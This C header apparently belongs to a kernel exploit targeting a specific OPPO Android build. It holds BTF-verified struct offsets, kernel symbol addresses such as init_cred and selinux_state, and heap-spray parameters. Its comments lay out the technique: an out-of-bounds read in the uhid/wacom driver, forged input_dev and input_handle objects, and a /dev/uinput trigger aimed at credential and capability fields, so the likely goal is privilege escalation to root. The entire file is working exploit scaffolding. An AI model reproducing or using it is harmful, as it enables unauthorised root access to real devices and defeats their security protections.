#ifndef KOZ_PMX110_COMMON_H
#define KOZ_PMX110_COMMON_H

#include <stdint.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <time.h>
#include <linux/input.h>

/* Target: OPPO PMX110 / ColorOS 17.0.2.301 / 6.18.21 g5489049 */
/* build.sh injects the tag; the fallback only exists for a bare make. */
#ifndef KOZ_BUILD
#define KOZ_BUILD "d75"
#endif
#define KOZ_TARGET_RELEASE "6.18.21-android17-5-g5489049a8442-ab16881216-4k"

/* --- target struct offsets (BTF verified) --- */
#define KOZ_UHID_INPUT_BUF     72
#define KOZ_UHID_EVENT_U        4
#define KOZ_UHID_INPUT2_DATA    2
#define KOZ_UHID_DATA_OFF      (KOZ_UHID_INPUT_BUF + KOZ_UHID_EVENT_U + KOZ_UHID_INPUT2_DATA)
#define KOZ_UHID_WAITQ_SELF    4464
#define KOZ_UHID_HEAD_OFF      4484
#define KOZ_UHID_OUTQ_OFF      4488
#define KOZ_UHID_WORKER_OFF    9200
#define KOZ_UHID_WORKER_FUNC   9224

#define KOZ_IDEV_SIZE          1600
#define KOZ_IDEV_ID            24
#define KOZ_IDEV_EVBIT         40
#define KOZ_IDEV_SWBIT         200
#define KOZ_IDEV_HLIST         1480
#define KOZ_IDEV_NODE          1496
#define KOZ_IDEV_NUM_VALS      1512
#define KOZ_IDEV_MAX_VALS      1516
#define KOZ_IDEV_VALS          1520
#define KOZ_IDEV_GRAB          488
#define KOZ_IDEV_EVENT_LOCK    496
#define KOZ_IDEV_ABSINFO_SIZE  24

#define KOZ_IH_DEV             24
#define KOZ_IH_HANDLER         32
#define KOZ_IH_EVENTS          40
#define KOZ_IH_OPEN             8
#define KOZ_IHANDLER_EVENT      8

/* input_buf scratch layout inside the anchor.  uhid_event.u.input2.data is
 * at uhid_device + 78 (6 mod 8), so every forged struct must sit at a
 * payload offset of 2 (mod 8): the kernel takes dev->event_lock (a
 * 4-byte qspinlock) on the forged input_dev, and an unaligned LL/SC or
 * LSE cmpxchg faults on arm64 (that was the first-fire panic). */
#define KOZ_COFF_H             514
#define KOZ_COFF_P             642
#define KOZ_COFF_D             802
#define KOZ_COFF_E             2402
#define KOZ_COFF_SCRATCH       2562

/* link-time symbols, g5489049 */
#define KOZ_LINK_IHE_DEFAULT   0xffffffc080e1f028ULL
#define KOZ_LINK_INJECT_EVENT  0xffffffc080e1baccULL
#define KOZ_LINK_UHID_WORKER   0xffffffc080f811ecULL
#define KOZ_LINK_SELINUX_STATE 0xffffffc08299a630ULL
#define KOZ_LINK_INIT_CRED     0xffffffc082712a50ULL
#define KOZ_LINK_INPUT_DEVLIST 0xffffffc082851480ULL

/* input_dev fields the fake object has to satisfy */
#define KOZ_IDEV_SW            448
#define KOZ_IDEV_EVENT         480
#define KOZ_IDEV_INHIBITED     1560
#define KOZ_IDEV_ABSBIT        152
#define KOZ_IDEV_ABSINFO       328

/* --- kernel data, g5489049 (BTF verified from kernel.btf) --- */
#define KOZ_LINK_PERCPU_OFFSET 0xffffffc0826ec360ULL /* __per_cpu_offset */
#define KOZ_LINK_RUNQUEUES     0xffffffc0826bedc0ULL
#define KOZ_RQ_NR_RUNNING      8
#define KOZ_RQ_CURR            3664
#define KOZ_RQ_CPU             3952

#define KOZ_TASK_PID           1816
#define KOZ_TASK_TGID          1820
#define KOZ_TASK_REAL_CRED     2304
#define KOZ_TASK_CRED          2312
#define KOZ_TASK_PTRACER_CRED  2296
#define KOZ_TASK_COMM          2328

#define KOZ_CRED_USAGE         0
#define KOZ_CRED_UID           8
#define KOZ_CRED_GID           12
#define KOZ_CRED_CAP_INH       48
#define KOZ_CRED_CAP_PRM       56
#define KOZ_CRED_CAP_EFF       64
#define KOZ_CRED_CAP_BSET      72
#define KOZ_CRED_CAP_AMB       80
#define KOZ_CRED_SECURITY      128
#define KOZ_CRED_RCU           168
#define KOZ_CRED_RCU_SIZE      16

#define KOZ_CAP_SYS_MODULE     16

/* identity blob: a copy of the static cred template, carried in the
 * anchor payload so the forged pointer target is always populated.  It
 * must not share a word with the EV_ABS scratch slot (2562): the kernel
 * writes an input_value there on every EV_ABS chain store. */
#define KOZ_COFF_IDBLOB       3002
#define KOZ_IDBLOB_SIZE       184
#define KOZ_IDBLOB_USAGE      0x70000000ULL
#define KOZ_RQ_IDLE           3680

/* anchor: a uhid digitizer whose forged ToolSerial usage array makes the
 * wacom driver read 32 bits at uhid_device + KOZ_SERIAL_BASE + 4*index. */
#define KOZ_SERIAL_BASE        80
#define KOZ_IDX_OF(off)        (((off) - KOZ_SERIAL_BASE) / 4)
#define KOZ_ANCHOR_NAME        "koz-anchor"
#define KOZ_ANCHOR_VID         0x056a

/* spray: one queued AF_UNIX skb is a kmalloc-2k object. */
#define KOZ_SPRAY_PAIRS        24
#define KOZ_SPRAY_LEN          1664
#define KOZ_SPRAY_COUNT        4096
#define KOZ_SPRAY_FIRST        4096
#define KOZ_PAD_REPORTS        4
#define KOZ_SKB_REQ            2048

/* uinput carrier: a userspace-created input_dev whose ->grab is pointed
 * at the anchor's fake input_handle, so one write(2) on /dev/uinput
 * drives the chain with no reclaim and no pad report.  The id qword is
 * what the input_dev_list walk matches: {bustype, vendor, product,
 * version} little endian. */
#define KOZ_ABS_AXES           32
#define KOZ_UIDEV_VENDOR       0x056a
#define KOZ_UIDEV_PRODUCT      0x3011
#define KOZ_UIDEV_NAME         "koz-chain-trigger"
#define KOZ_UIDEV_ID_QWORD     0x00003011056a0006ULL

/* tracefs (the kmem probe is armed through kmem/rss_stat/trigger). */
#define KOZ_TRACE_DIR          "/sys/kernel/tracing"

/* fsync keeps the last step on disk when the chain hangs or panics
 * before the page cache is flushed. */
#define KOZ_LOG(fmt, ...) do { \
    printf(fmt "\n", ##__VA_ARGS__); \
    fflush(stdout); \
    (void)!fsync(STDOUT_FILENO); \
} while (0)

static inline long long koz_now_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

#endif
